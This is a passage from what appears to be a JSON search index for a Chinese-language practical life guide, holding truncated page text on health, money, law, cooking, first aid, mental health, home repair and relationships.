五、住酒店 □ 看评价里的\"隔音\"\"卫生\" □ 确认是否含早餐 □ 检查门锁、猫眼 □ 记下逃生通道位置 □ 贵重物品别留房间 ::: warn 独自出行 把行程告诉家人/朋友。 晚上别去偏僻地方"
 },
 {
  "t": "作息与用眼健康",
  "s": "生活与硬件 · 坐姿、20-20-20、睡眠、运动",
  "u": "pages/138-health.html",
  "k": " 作息与用眼健康 天天对着屏幕， 这两个是最容易垮的。 ![身体垮了学什么都白搭](../assets/img/health.svg) 一、久坐的危害 问题 原因 腰疼 坐姿不对、椅子支撑差 颈椎疼 低头看屏幕 手腕疼 鼠标手（腕管综合征） 眼睛干涩 长时间不眨眼 二、正确的坐姿 屏幕顶端 ≈ 视线水平（或略低） 眼睛到屏幕 50~70cm 手肘 ≈ 90 度 腰有支撑 脚能平放地面 ::: tip 最简单的改善 把笔记本垫高 + 外接键盘 。 笔记本直接放桌上，脖子一定低头。 ::: 三、20 20 20 法则 每 20 分钟 看 20 英尺（约 6 米）外 持续 20 秒 让睫状肌放松。 四、护眼设置 设置 建议 亮度 与环境光接近 色温 夜间调暖 夜间模式 睡前 1 小时开 字号 宁可大一点 背景 别用纯白（微灰更舒服） ::: warn 防蓝光眼镜 效果有限。 真正有用的是：减少屏幕时间、多远眺、别在黑暗中看屏幕。 ::: 五、眼睛干涩 □ 有意识地多眨眼 □ 用人工泪液（不含防腐剂的） □ 加湿器（空调房） □ 别用手揉 持续干涩、视力模糊 → 去医院，别拖。 六、颈椎与腰 动作 频率 站起来走动 每小时 扩胸、转肩 每 2 小时 拉伸颈部 每天 靠墙站 每天 5 分钟 \"米字操\"（用头写米字）对颈椎有帮助，但动作要慢。 七、睡眠 建议 原因 固定时间睡/起 稳定生物钟 "
 },
 {
  "t": "理财与记账",
  "s": "生活与硬件 · 三账户法、应急金、防骗",
  "u": "pages/152-money.html",
  "k": " 理财与记账 不是\"发财\"，是 别月光、别踩坑。 ![先记账，再存钱](../assets/img/money.svg) 一、先记账 不记账，永远不知道钱去哪了。 方法 说明 App 记账 随手记、鲨鱼记账 微信/支付宝账单 已自动记录，月底看 表格 最自由 分类只看四五类就够 ： 吃饭、住行、娱乐、学习、其他 二、三个账户法 账户 比例 用途 日常 50% 吃饭、房租、交通 储蓄 30% 存起来不动 自我 20% 学习、旅行、爱好 ::: tip 工资到账先存 到账当天转 30% 到另一个账户 ，剩下的才花。 \"月底剩多少存多少\" = 永远存不下。 ::: 三、应急金 先存够 3~6 个月的生活费 ，再谈投资。 状态 建议 刚工作 先存 3 个月 有家庭 6 个月 收入不稳定 6~12 个月 这笔钱只放活期/货币基金，不要投资。 四、负债怎么排 1. 高息负债（信用卡分期、网贷）→ 优先还 2. 中等（消费贷） 3. 低息（房贷）→ 可以慢慢还 ::: danger 远离这些 校园贷 / 套路贷 年化 24% 的任何借款 \"零首付\"分期买非必需品 ::: 五、投资的真相 类别 风险 说明 银行存款 极低 收益低 货币基金 极低 余额宝类 债券基金 低 波动小 指数基金 中 长期看涨，短期会跌 个股 高 需要研究 期货/杠杆 极高 别碰 ::: danger 三条铁律 ① 不懂的不"
 },
 {
  "t": "生活法律常识",
  "s": "生活与硬件 · 劳动合同、租房、消费维权",
  "u": "pages/154-legal.html",
  "k": " 生活法律常识 不用背法条， 知道边界在哪。 ::: warn 声明 以下是常识性提醒， 不构成法律意见 。 具体纠纷请咨询律师或法律援助（12348）。 ::: ![知道边界在哪](../assets/img/legal.svg) 一、劳动合同 必须签，且要有一份在自己手上。 条款 注意 合同期限 试用期长度有上限 工资 写清数额、发放日 工作内容 别写\"服从安排\" 社保 必须缴 （不缴违法） 违约金 只有培训/竞业才能约定 试用期上限 合同期限 试用期最长 < 1 年 1 个月 1~3 年 2 个月 ≥ 3 年 6 个月 ::: tip 试用期也有底线 工资 ≥ 转正的 80% 也要交社保 不能随便辞退 ::: 二、加班与工资 工作日加班：1.5 倍 休息日加班：2 倍（或调休） 法定节假日：3 倍 \"自愿加班\"也要有记录。 保留打卡、聊天记录。 三、离职 情况 提前通知 正式员工 30 天 书面 试用期 3 天 公司违法（欠薪等） 可立即解除并要求赔偿 离职证明必须给 ，不给可以仲裁。 四、租房 □ 看房产证 + 身份证（确认是房东） □ 合同写清押金、租期、维修责任 □ 拍照记录房屋现状 □ 水电表底数写进合同 □ 转账留记录（别给现金） 二房东要有房东的授权书。 五、消费维权 情况 权利 网购 7 天 无理由退货（部分商品除外） 假货 退一赔三（不足 500 按 500）"
 },
 {
  "t": "做饭入门",
  "s": "生活与硬件 · 基本功、五道菜、安全、省钱",
  "u": "pages/167-cooking.html",
  "k": " 做饭入门 一项能省很多钱、也能救命的基本技能。 ![先别买一堆锅](../assets/img/cook.svg) 一、先买这些 类别 清单 锅 一口炒锅 + 一口汤锅 刀具 一把主厨刀 + 一块砧板 调味 盐、生抽、老抽、蚝油、糖、醋、料酒 基础 油、米、面、鸡蛋 工具 铲子、漏勺、量杯 先别买一堆，用起来再补。 二、三个基本功 ① 火候 火 用途 大火 爆炒、烧水 中火 煎、炖 小火 收汁、慢炖 ② 油温 状态 温度 用途 三四成热 100℃ 滑炒 五六成热 150℃ 大部分炒菜 七八成热 200℃ 爆炒、炸 筷子插进油里有小泡泡 ≈ 五六成热。 ③ 调味顺序 先咸（盐、酱油）→ 后鲜（蚝油、鸡精）→ 最后香（香油、葱花） 三、五道入门菜 ① 番茄炒蛋 1. 鸡蛋打散，加一点盐 2. 热油，炒蛋，凝固就盛出 3. 番茄切块下锅，炒出汁 4. 倒回鸡蛋，加盐、糖少许 5. 翻炒出锅 ② 青椒肉丝 1. 肉切丝，加生抽、料酒、淀粉抓匀腌 10 分钟 2. 热油滑炒肉丝，变色盛出 3. 炒青椒，断生 4. 倒回肉丝，加盐、生抽 ③ 西红柿鸡蛋面 1. 炒番茄出汁 2. 加水烧开 3. 下面条 4. 打蛋花 5. 调味 ④ 清炒时蔬 热油 → 蒜末爆香 → 下菜 → 大火快炒 → 加盐 → 出锅 绿叶菜要大火快炒，久了会黄。 ⑤ 蒸蛋 1. 鸡蛋 : 温水 = 1 : 1.5 2. "
 },
 {
  "t": "健康饮食",
  "s": "生活与硬件 · 餐盘法、外卖怎么点、三个少吃",
  "u": "pages/168-diet.html",
  "k": " 健康饮食 不用算卡路里， 记住几条就够。 ![一半蔬菜，四分之一主食](../assets/img/diet.svg) 一、一餐怎么搭 1/2 蔬菜 1/4 主食（米饭/面/薯类） 1/4 蛋白质（肉/蛋/豆/鱼） 这是最简单的\"餐盘法\"。 二、每天吃什么 类别 建议 主食 一半换成粗粮（糙米、燕麦、玉米） 蔬菜 300~500g，深色占一半 水果 200~350g 蛋白质 鸡蛋 1 个、奶 300ml、肉 100~150g 油盐 油 ≤ 30g，盐 ≤ 5g 水 1500~1700ml 三、蛋白质来源 来源 特点 鸡蛋 最优质，便宜 牛奶/酸奶 补钙 鱼虾 低脂高蛋白 鸡胸肉 健身首选 豆制品 植物蛋白 别只吃肉，也别完全不吃肉。 四、外卖怎么点 建议 原因 少点油炸 热量高 加一份蔬菜 外卖普遍缺菜 米饭减半 主食容易过量 少喝含糖饮料 一杯可乐 ≈ 一碗饭 汤别太咸 钠超标 五、常见误区 误区 真相 不吃晚饭能瘦 容易反弹，且伤胃 只吃水果减肥 缺蛋白，掉肌肉 无糖饮料随便喝 代糖也有影响 喝汤最有营养 营养主要在肉里 隔夜菜一定致癌 冷藏保存 1~2 天问题不大 六、三个\"少吃\" 少糖：饮料、甜点 少油：油炸、肥肉 少盐：腌制品、重口味 这三个是慢性病的主要推手。 七、三餐节奏 早餐：7~9 点，别不吃 午餐：12 点左右 晚餐：18~20 点，别太晚 睡前三小时不进食。"
 },
 {
  "t": "社交与人际",
  "s": "生活与硬件 · 见面、拒绝、帮忙、维系关系",
  "u": "pages/169-social.html",
  "k": " 社交与人际 不用变外向， 只要会基本的相处。 ![会说不，才会相处](../assets/img/social.svg) 一、三个基本原则 1. 不评价别人没问你的选择 2. 不打听别人没主动说的隐私 3. 说过的话记得（名字、承诺、细节） 第三条最容易被低估。 二、第一次见面 做法 效果 记住对方名字 好感度最高 多问少说 显得有兴趣 找到共同点 话题能继续 不打断 基本礼貌 ::: tip 记名字的方法 听到名字立刻在心里重复一遍，并和某个特征关联。 \"张三，穿蓝衣服的那个\"。 ::: 三、聊天怎么不冷场 1. 从环境开始（今天人真多） 2. 问开放问题（你怎么想到来这个的） 3. 顺着对方的话往下问 4. 分享自己的一点（别只问不答） 避免\"查户口式\"提问。 四、拒绝别人 场景 说法 没时间 \"这周排满了，下周可以吗\" 不想做 \"这个我不太擅长，怕耽误你\" 借钱 \"我手头也紧\"（不用详细解释） ::: warn 拒绝不需要长篇理由 理由越多越像借口。 简短、明确、不道歉过度。 ::: 五、被冒犯时 1. 先确认是不是自己想多了 2. 单独说，别当众 3. 说感受，不说人品 \"你刚才那句话让我有点不舒服\" ❌ \"你怎么这么没素质\" 六、群里/线上相处 做法 原因 别发语音（除非对方要） 不方便听 别问\"在吗\" 直接说事 别在群里争论 容易失控 转发前核实 造谣要担责 七、找人"
 },
 {
  "t": "时间管理与拖延",
  "s": "生活与硬件 · 任务拆解、时间块、减少干扰",
  "u": "pages/170-time.html",
  "k": " 时间管理与拖延 不是时间不够， 是注意力被切碎了。 ![拖延的是开始，不是过程](../assets/img/time.svg) 一、先记录，再管理 连续记三天 ，每小时在做什么。 你会发现： 真正专注的时间：2~3 小时 刷手机/走神：4~5 小时 大多数人高估了自己的效率。 二、拖延的真相 表面原因 真实原因 \"没时间\" 任务太大，不知道从哪开始 \"等状态好\" 害怕做不好 \"先放松一下\" 即时反馈太诱人 ::: tip 破解方法 只做 5 分钟。 \"打开文档写一行字\"——开始了就停不下来。 拖延的是\"开始\"，不是\"过程\"。 ::: 三、任务拆解 ❌ 写论文 ✅ ① 列提纲 ② 找 3 篇资料 ③ 写引言 300 字 每一步都要小到\"现在就能做\"。 四、时间块 09:00 10:30 写代码（不碰手机） 10:30 10:45 休息 10:45 12:00 写文档 同一时间只做一件事。 五、四象限 紧急 不紧急 重要 马上做 安排时间做 不重要 尽量委托 少做 大多数人被困在\"紧急不重要\"里。 \"重要不紧急\"（学习、锻炼、复盘）才是拉开差距的。 六、减少干扰 □ 手机放另一个房间 □ 关掉非必要通知 □ 用专注模式 □ 一次只开一个窗口 □ 戴耳机（降噪/白噪音） ::: tip 最大的干扰是手机 研究发现， 手机在视线内就会降低专注力 ，即使没在看。 放远一点。 ::: 七、"
 },
 {
  "t": "手机摄影基础",
  "s": "生活与硬件 · 构图、光线、人像、后期",
  "u": "pages/183-photography.html",
  "k": " 手机摄影基础 不用买单反， 手机就能拍好看。 ![手机也能拍好看](../assets/img/photo.svg) 一、构图的四个基本法 方法 说明 三分法 主体放在交叉点上 对称 建筑、倒影 引导线 路、栏杆把视线引向主体 留白 别塞满，留出呼吸感 ::: tip 打开网格线 相机设置里开\"网格\"，九宫格辅助构图。 这是最有效的第一步。 ::: 二、光线 光 特点 适合 顺光 主体亮，平淡 记录 侧光 有立体感 人像、静物 逆光 有轮廓光 剪影、氛围 散射光 柔和（阴天） 人像最友好 避开正午顶光 （脸上有阴影）。 日出后、日落前一小时最好看 （黄金时刻）。 三、对焦与曝光 点屏幕对焦 → 出现方框 上下滑动小太阳 → 调亮度 长按 → 锁定对焦/曝光（AE/AF Lock） 四、人像 □ 别拍正面大头照，侧一点 □ 背景干净 □ 眼睛在画面上 1/3 处 □ 用自然光，别开闪光灯 □ 连拍挑表情 五、拍食物 □ 靠窗自然光 □ 45 度或俯拍 □ 别开闪光灯（反光难看） □ 用手/餐具做前景 □ 拍完调一下对比度 六、拍风景 □ 地平线要平 □ 找前景（树、石头）增加层次 □ 广角拍大场景，长焦拍局部 □ 用 HDR 保留明暗细节 七、夜景 □ 手要稳（靠墙/用三脚架） □ 用夜景模式 □ 别放大（数码变焦会糊） □ 找光源，别拍纯黑 八、后期 工具 特点 手机自带相册 够"
 },
 {
  "t": "音乐与耳机",
  "s": "生活与硬件 · 音质、蓝牙编码、听力保护",
  "u": "pages/184-music.html",
  "k": " 音乐与耳机 天天听歌， 但可能一直听的是\"糊的\"。 ![音量不超过 60%](../assets/img/music.svg) 一、音质从哪来 音源质量 耳机素质 播放设备 从最短板补起。 音源 质量 流媒体标准 128~320 kbps 无损（FLAC） 接近 CD Hi Res 更高 ::: tip 先别急着买耳机 用普通耳机听 320kbps 和无损，多数人分不出来。 先确认你的音源不是被压缩得很惨。 ::: 二、耳机类型 类型 特点 适合 入耳式 隔音好、便携 通勤、运动 头戴式 声场大、舒适 家里、办公 开放式 声场自然，漏音 安静环境 降噪式 隔绝环境 地铁、飞机 三、关键参数（看懂就好） 参数 含义 阻抗 高阻抗需要耳放 灵敏度 越高越容易推响 频响范围 20Hz~20kHz 是人的听觉范围 手机直推，选低阻抗（≤32Ω）+ 高灵敏度。 四、蓝牙编码 编码 特点 SBC 最基础 AAC 苹果常用 aptX 安卓，延迟低 LDAC 索尼，音质最好 但要手机和耳机都支持才行。 五、听力保护（重要） ::: danger 60/60 原则 音量不超过 60%，连续不超过 60 分钟。 长期大音量听歌，听力损伤 不可逆 。 ::: 做法 说明 控制音量 能听到环境声为宜 用降噪 环境吵时不自觉调大 定时休息 每小时摘下来一会儿 别戴着睡 睡着了音量不可控 六、听力自测信号 "
 },
 {
  "t": "养宠入门",
  "s": "生活与硬件 · 成本、疫苗、绝育、常见病",
  "u": "pages/185-pets.html",
  "k": " 养宠入门 不是买回来就行， 是十几年的责任。 ![十几年的事，想清楚](../assets/img/pets.svg) 一、先想清楚 □ 每天有时间陪吗（狗需要遛） □ 经济能负担吗（粮、疫苗、看病） □ 住的地方允许养吗 □ 出差/放假怎么办 □ 家人同意吗 □ 能接受掉毛、叫、拆家吗 ::: warn 养之前先算账 项目 每年大概 猫粮/狗粮 1000~3000 疫苗驱虫 500~1000 医疗（意外） 可能几千 用品 500~2000 生病一次可能花掉一个月工资。 ::: 二、猫 vs 狗 猫 狗 时间 相对独立 需要遛 空间 小户型可以 需要活动空间 叫声 少 可能扰邻 黏人 看性格 通常很黏 花费 略低 略高 三、领养 vs 购买 方式 优点 注意 领养 救助生命、便宜 可能有健康/行为问题 正规猫舍/犬舍 血统、健康有保障 贵 后院/宠物店 便宜 健康风险高 拒绝\"星期狗/星期猫\"（买回来一周就病）。 四、接回家第一周 □ 准备好：粮、水碗、猫砂盆/尿垫、窝 □ 先隔离在一个小空间 □ 别急着洗澡、别急着带出门 □ 观察吃喝拉撒 □ 一周后体检、打疫苗 五、疫苗与驱虫 项目 频率 猫三联/狗四联 幼年 3 针，成年每年 1 针 狂犬疫苗 每年 体内驱虫 3 个月一次 体外驱虫 1~3 个月一次 必须去正规医院。 六、绝育 好处 说明 减少疾病 子宫蓄脓、乳腺肿瘤 减少"
 },
 {
  "t": "旅行规划",
  "s": "生活与硬件 · 预算、行程、订票、安全",
  "u": "pages/186-travel-plan.html",
  "k": " 旅行规划 说走就走很浪漫， 但规划过的旅行更舒服。 ![一天两三个点就够](../assets/img/travelplan.svg) 一、先定四件事 1. 去哪（目的地） 2. 几天（时间） 3. 多少钱（预算） 4. 和谁（同行） 这四个定了，其他都好办。 二、预算怎么算 项 占比 交通 30~40% 住宿 25~30% 吃 15~20% 门票/玩 10~15% 购物/备用 10% 留 10% 应急。 三、行程怎么排 每天 2~3 个主要景点，别排满 景点之间考虑交通时间 留半天机动（下雨/累了） ::: warn 最常见的错误 一天排 6 个景点 —— 最后全在赶路，什么都没看好。 ::: 四、订票顺序 1. 大交通（机票/火车）—— 越早越便宜 2. 住宿 —— 旺季要提前 3. 门票 —— 热门景点要预约 4. 当地交通 五、住宿怎么选 类型 特点 酒店 稳定、有服务 民宿 有特色、可能踩雷 青旅 便宜、能认识人 公寓 适合多人、能做饭 看评价重点：位置、隔音、卫生。 六、行李清单 证件：身份证、学生证、驾照 电子：手机、充电器、充电宝、转换头 衣物：按天气，多带一件外套 洗漱：旅行装 药品：感冒药、肠胃药、创可贴 其他：雨伞、水杯、收纳袋 充电宝必须随身，不能托运。 七、出发前检查 □ 证件在包里 □ 酒店地址截图 □ 离线地图下载 □ 车票/机票信息保存 □ 告诉家"
 },
 {
  "t": "急救常识",
  "s": "生活常识 · CPR、窒息、出血、烫伤、中暑",
  "u": "pages/201-first-aid.html",
  "k": " 急救常识 关键时刻能救命的， 不是医术，是前几分钟你做了什么。 ::: warn 免责 本篇是常识科普， 不能替代专业急救培训 。 有条件的话，去红十字会或社区报名一次 CPR + AED 培训 ，两小时，很有用。 ::: ![关键时刻，先做对三件事](../assets/img/first aid.svg) 一、先记住三个\"不要\" 场景 不要做 为什么 有人倒地 不要随便搬动 可能颈椎受伤 抽搐 不要往嘴里塞东西 会咬断牙齿/窒息 溺水 不要直接下水救 可能一起出事 先打 120，再判断能做什么。 二、判断意识与呼吸 拍肩膀 + 大声喊：\"你还好吗？\" ↓ 没反应 看胸口有没有起伏（5~10 秒） ↓ 没有呼吸 / 只有濒死喘息 开始心肺复苏 三、心肺复苏（CPR） 顺序：叫 → 叫 → 压 1. 叫：拍打呼喊，看有无反应 2. 叫：让人打 120，取 AED 3. 压：胸外按压 按压要点 项 标准 位置 两乳头连线中点（胸骨下半部） 手势 双手交叠，掌根用力，手臂垂直 深度 5~6 cm 频率 100~120 次/分钟 回弹 每次让胸口完全回弹 《最炫民族风》的节奏差不多就是 100~120 次/分钟。 ::: tip 不会人工呼吸怎么办 只做胸外按压（Hands only CPR）也比不做强。 持续按到救护车来，或按到人恢复呼吸。 ::: 四、AED（自动体外除颤器） 地铁"
 },
 {
  "t": "看病与用药",
  "s": "生活常识 · 挂科、描述症状、用药铁律",
  "u": "pages/202-medical.html",
  "k": " 看病与用药 大部分人不会看病， 白排队、白花钱、白受罪。 ::: warn 免责 本篇只讲流程和常识， 不提供诊断 。 身体不适请就医，用药遵医嘱。 ::: ![会描述症状，少排一次队](../assets/img/medical.svg) 一、挂哪个科 症状 科室 发烧、咳嗽、咽痛 呼吸内科 / 发热门诊 腹痛、腹泻 消化内科 头痛、头晕 神经内科 心慌、胸闷 心内科 腰痛、关节痛 骨科 / 风湿免疫科 皮肤问题 皮肤科 眼睛 眼科 牙痛 口腔科 女性生理问题 妇科 说不清哪不舒服 全科 / 普通内科 拿不准就挂全科，医生会告诉你转哪个科。 二、看病前准备什么 □ 身份证、医保卡 □ 之前的检查报告、病历 □ 正在吃的药（拍照或带上盒子） □ 症状清单（见下） □ 想问的问题（写下来） 三、怎么描述症状（很重要） 按这个顺序说，医生问得少、判断快： ① 什么时候开始的 ② 什么部位、什么样的感觉（疼是刺痛/胀痛/绞痛） ③ 多严重（1~10 分打几分） ④ 什么情况下加重/缓解 ⑤ 有没有伴随症状（发烧、呕吐、头晕） ⑥ 吃过什么药、有没有效果 例 ： 三天前开始，右下腹持续胀痛，7 分， 走路和咳嗽时更疼，伴随低烧 37.8， 吃了布洛芬效果不明显。 ::: tip 别只说\"不舒服\" \"我不舒服\"医生只能追问十句。 结构化描述能省一半时间。 ::: 四、看懂常见检查 检查 看"
 },
 {
  "t": "心理健康与情绪",
  "s": "生活常识 · 焦虑、抑郁信号、求助方式",
  "u": "pages/203-mental.html",
  "k": " 心理健康与情绪 情绪不是\"想开点\"就能解决的， 它和感冒一样需要被认真对待。 ::: warn 免责 本篇是科普， 不替代专业诊断 。 持续两周以上情绪低落、影响生活，请找精神科或心理科。 ::: ![情绪也需要被照顾](../assets/img/mental.svg) 一、先破三个误解 误解 真相 \"心理问题是矫情\" 它和高血压一样是健康问题 \"想开点就好了\" 大脑的状态不是靠意志力切换的 \"看心理医生=有病\" 就像健身教练，越早越好 二、情绪和情绪障碍的区别 正常情绪 需要关注 持续时间 几小时到几天 两周以上 影响 还能正常生活 影响吃饭、睡觉、工作 原因 有明确事件 可能说不清 判断标准不是\"难不难过\"，是\"还能不能正常生活\"。 三、常见信号 □ 持续低落、提不起兴趣 □ 睡眠明显变化（失眠或嗜睡） □ 食欲明显变化 □ 注意力下降、记不住事 □ 容易烦躁、发火 □ 觉得自己没用、拖累别人 □ 反复想到死亡 ::: danger 出现\"活着没意思\"的念头 立刻告诉身边的人，或打心理援助热线。 全国心理援助热线： 12356 （部分地区） 北京心理危机干预中心： 010 82951332 这不是软弱，是求救，而求救是对的。 ::: 四、焦虑：身体先报警 焦虑不只是\"想太多\"，会有身体反应： 心慌、手抖、出汗 胸闷、呼吸急促 胃不舒服、腹泻 头晕、失眠 这容易被当成心脏病去"
 },
 {
  "t": "运动与体能",
  "s": "生活常识 · 有氧/力量、入门安排、防受伤",
  "u": "pages/204-fitness.html",
  "k": " 运动与体能 不用练成肌肉男， 只要能爬楼不喘、搬东西不闪腰。 ![能爬楼不喘，就是好体能](../assets/img/fitness.svg) 一、先搞清两个词 类型 特点 例子 有氧 长时间、中低强度、能说话 快走、慢跑、游泳、骑车 无氧/力量 短时间、高强度、会累 深蹲、俯卧撑、举铁 两个都要练：有氧练心肺，力量练肌肉和骨密度。 二、每周怎么安排（最低标准） 有氧：每周 150 分钟中等强度（≈ 每天 20~30 分钟快走） 力量：每周 2 次，每次 20 分钟 拉伸：每天 5 分钟 这是世界卫生组织给成年人的最低建议。 三、久坐的人先做这个 不用去健身房，先解决三件事： 问题 动作 脖子僵 收下巴（双下巴动作）10 次 × 3 组 圆肩驼背 靠墙站 5 分钟、门框拉伸 腰疼 臀桥、平板支撑（从 20 秒开始） ::: tip 最有效的\"运动\" 每小时站起来 2 分钟。 比下班后猛练一小时更能改善久坐伤害。 ::: 四、力量入门（自重） 动作 练哪 要点 深蹲 腿臀 膝盖别内扣，蹲到大腿平行 俯卧撑 胸肩 身体成一条线，别塌腰 臀桥 臀腰 顶起时夹紧臀 平板支撑 核心 别塌腰别撅屁股 引体向上 背 做不了用弹力带辅助 每个动作 3 组，每组做到\"还能再做 2~3 个\"就停。 五、跑步怎么开始 第 1~2 周：快走 30 分钟 第 3~4 周：走 3 分钟 + 慢跑 1 分钟"
 },
 {
  "t": "睡眠科学",
  "s": "生活常识 · 睡眠周期、失眠、睡前流程",
  "u": "pages/205-sleep.html",
  "k": " 睡眠科学 睡不好， 白天的一切都白搭。 ![睡好了，白天才算数](../assets/img/sleep.svg) 一、睡眠是分阶段的 浅睡 → 深睡 → REM（快速眼动） 一个周期约 90 分钟，一晚 4~6 个周期 阶段 作用 深睡 身体修复、免疫 REM 记忆整理、情绪处理 浅睡 过渡 ::: tip 为什么\"睡 6 小时\"也够 看的是完整周期数，不是总时长。 6 小时 ≈ 4 个周期，如果睡得连续，也够用。 ::: 二、睡不够会怎样 影响 表现 注意力 反应变慢，容易出错 记忆 学了记不住 情绪 易怒、焦虑 代谢 食欲增加、容易胖 免疫 容易感冒 熬夜学的东西，第二天基本忘光。 三、失眠的三个原因 类型 表现 入睡困难 躺下脑子停不下来 易醒 半夜醒多次 早醒 凌晨三四点醒了睡不着 四、能立刻用的方法 ① 固定起床时间（最重要） 不管几点睡，每天同一时间起。 比\"早睡\"更容易做到，而且能重建生物钟。 ② 睡前 1 小时不看手机 蓝光抑制褪黑素，内容让大脑兴奋。 ③ 20 分钟法则 躺 20 分钟睡不着就起来 ，做点无聊的事（看书、听白噪音），有困意再回去。 别在床上翻来覆去——那会让大脑把\"床\"和\"焦虑\"关联起来。 ④ 4 7 8 呼吸 吸 4 秒 → 屏 7 秒 → 呼 8 秒，重复 4 轮 ⑤ 卧室条件 暗：遮光窗帘 / 眼罩 凉：18~22℃ 静：耳塞 / 白噪音"
 },
 {
  "t": "金融常识",
  "s": "生活常识 · 征信、信用卡、贷款、保险",
  "u": "pages/206-finance.html",
  "k": " 金融常识 不懂这些， 迟早要交学费。 ::: warn 免责 本篇是常识科普， 不构成投资建议 。 涉及具体金融决策，请咨询专业人士。 ::: ![不懂这些，迟早交学费](../assets/img/finance.svg) 一、征信：你的\"经济身份证\" 央行征信报告记录 ： □ 信用卡还款记录 □ 贷款还款记录 □ 逾期记录 □ 查询记录 影响 ：房贷、车贷、信用卡审批，甚至部分公司入职。 ::: danger 征信的坑 ① 逾期一天也可能上征信 （部分银行有宽限期） ② 频繁申请贷款/信用卡 → 查询记录过多 → 影响评分 ③ 给别人做担保 → 对方不还，你的征信也受影响 ::: 每年可以免费查 2 次 ： pbccrc.org.cn 或银行 App。 二、信用卡：工具，不是额度 要点 说明 免息期 20~50 天， 全额还款才有 最低还款 只还 10%， 剩余按日息万分之五算 分期 手续费看起来低，实际年化 13%~18% 取现 没有免息期，当天开始算利息 记住：信用卡赚钱靠你分期和逾期。 三、贷款的几个关键数 名词 意思 年利率（APR） 名义年化 实际年化（IRR） 算上手续费、还款方式后的真实成本 等额本息 每月还一样多，前期利息多 等额本金 每月还的本金一样，总额少但前期压力大 ::: warn 别只看\"月费率 0.6%\" \"月费率 0.6%\"看起来一年 7.2%。"
 },
 {
  "t": "居家维修",
  "s": "生活常识 · 跳闸、漏水、堵塞、换灯",
  "u": "pages/207-home-repair.html",
  "k": " 居家维修 换灯泡、通下水道、跳闸—— 这些不用请人。 ![这些小修，不用请人](../assets/img/home repair.svg) 一、先记住一条安全线 ::: danger 三件事别自己干 ① 动 燃气 管道（必须持证） ② 动 配电箱主线路 （找电工） ③ 拆 承重墙 （违法且危险） ::: 其他小修小补，自己来省钱又省事。 二、跳闸怎么办 1. 先把所有大功率电器拔掉 2. 打开配电箱，看哪个开关跳了（一般是\"啪\"一下掉下去） 3. 推回去（有的需要先按复位小按钮） 4. 如果一推又跳 → 有短路或漏电，别硬推，找电工 开关类型 长什么样 空气开关 只有拨杆 漏电保护器 拨杆 + 一个\"T\"或\"复位\"按钮 漏电跳闸时，要先按复位按钮再推。 三、换灯泡 / 灯管 1. 关开关（最好拉闸） 2. 等灯泡冷却（烫） 3. 拧下旧的，装新的 4. 注意瓦数和接口型号（E27 / E14 / GU10） ::: warn LED 灯要注意 有些 LED 灯和调光开关不兼容，会闪。 换之前看包装上的\"是否可调光\"。 ::: 四、水龙头滴水 九成是阀芯老化。 1. 关总阀 2. 拆下手柄（通常有个小螺丝在标志盖下） 3. 拧下压盖，取出旧阀芯 4. 拿着旧阀芯去五金店买同款 5. 装回去 成本：阀芯十几块；请人上门：50~100。 五、下水道堵了 方法 适用 皮搋子 轻微堵塞 "
 },
 {
  "t": "收纳与清洁",
  "s": "生活常识 · 断舍离、分区、除污除味",
  "u": "pages/208-organize.html",
  "k": " 居家收纳与清洁 房间乱不是\"懒\"， 是东西没有固定的家。 ![东西有家，房间就不乱](../assets/img/organize.svg) 一、先做\"减法\"再谈收纳 收纳工具买得再多，东西不减还是乱。 三类分法 ① 一年没用过 → 处理（捐 / 卖 / 扔） ② 有用但不常用 → 收起来 ③ 每天用 → 放在手边 二、收纳的三个原则 原则 说明 就近 在哪用就放哪（剪刀在桌上，不在储物间） 竖放 能立起来的别叠（衣服、盘子、书） 看得见 透明盒/标签，不然会重复买 ::: tip \"二八原则\" 看得见的地方放 20% 常用的，80% 收进柜子。 全塞柜子＝每天开柜；全摆出来＝视觉噪音。 ::: 三、分区：按动线布置 进门 → 挂衣区、钥匙托盘 坐下 → 随手放手机、水杯 睡前 → 床头放书、充电线 跟着\"人的动线\"而不是\"东西的类别\"来布置。 四、几个具体场景 桌面 □ 只留每天用的 □ 一根线（多用插排收一起） □ 一个\"临时区\"放待处理的东西，每周清一次 衣柜 做法 好处 按季节分 当季的放手边 竖着叠 一眼看到全部 统一衣架 视觉整齐、省空间 按颜色/长度排 找起来快 厨房 □ 调料放灶台边，用转盘/分层架 □ 常用锅具挂起来 □ 冰箱按\"上层熟食、下层生食\"分区 卫生间 □ 干湿分离 □ 台面只放每天用的 □ 清洁剂统一收在一个篮子 五、清洁的基本顺序 从上到下、从里到"
 },
 {
  "t": "亲密关系与边界",
  "s": "生活常识 · 沟通模板、吵架、什么时候该走",
  "u": "pages/209-relationship.html",
  "k": " 亲密关系与边界 会相处， 比会恋爱重要得多。 ![会相处，比会恋爱重要](../assets/img/relationship.svg) 一、先说清楚\"边界\" 边界不是\"划清界限\"，是\"我知道我要什么，也尊重你要什么\"。 有边界 没边界 能说\"我不喜欢这样\" 忍着，然后爆发 拒绝时不内疚 讨好所有人 尊重对方的选择 强行改变对方 ::: tip 一句判断 一段关系里，你能不能说\"不\"而不怕失去？ 如果不能，那多半不是\"爱得深\"，是边界没立起来。 ::: 二、沟通的三句模板 ① 说事实：昨天你答应六点到，八点才到 ② 说感受：我一个人等着，有点失落 ③ 说需求：下次晚到，能不能提前告诉我一声 别用\"你总是\"\"你从来\"。 那是在攻击人，不是在说事。 三、吵架的正确姿势 该做 别做 就事论事 翻旧账 说自己的感受 评价对方人格 暂停一下再谈 冷战好几天 吵完能和解 记仇 ::: warn 冷战最伤 沉默不是\"冷静\"，是\"惩罚\"。 可以说\"我现在很气，给我半小时\"，但 要给个时间点 。 ::: 四、什么时候该结束 □ 反复贬低、羞辱你 □ 控制你的社交、财务 □ 动手，或威胁动手 □ 让你越来越不像自己 □ 你开始害怕和他说话 ::: danger 一条底线 暴力只有 0 次和无数次。 第一次发生就该认真对待，别信\"他保证不会有下次\"。 ::: 五、和家人相处 场景 做法 父母催婚/催考"
 },
 {
  "t": "育儿常识",
  "s": "生活常识 · 喂养、发烧、安全、立规矩",
  "u": "pages/210-parenting.html",
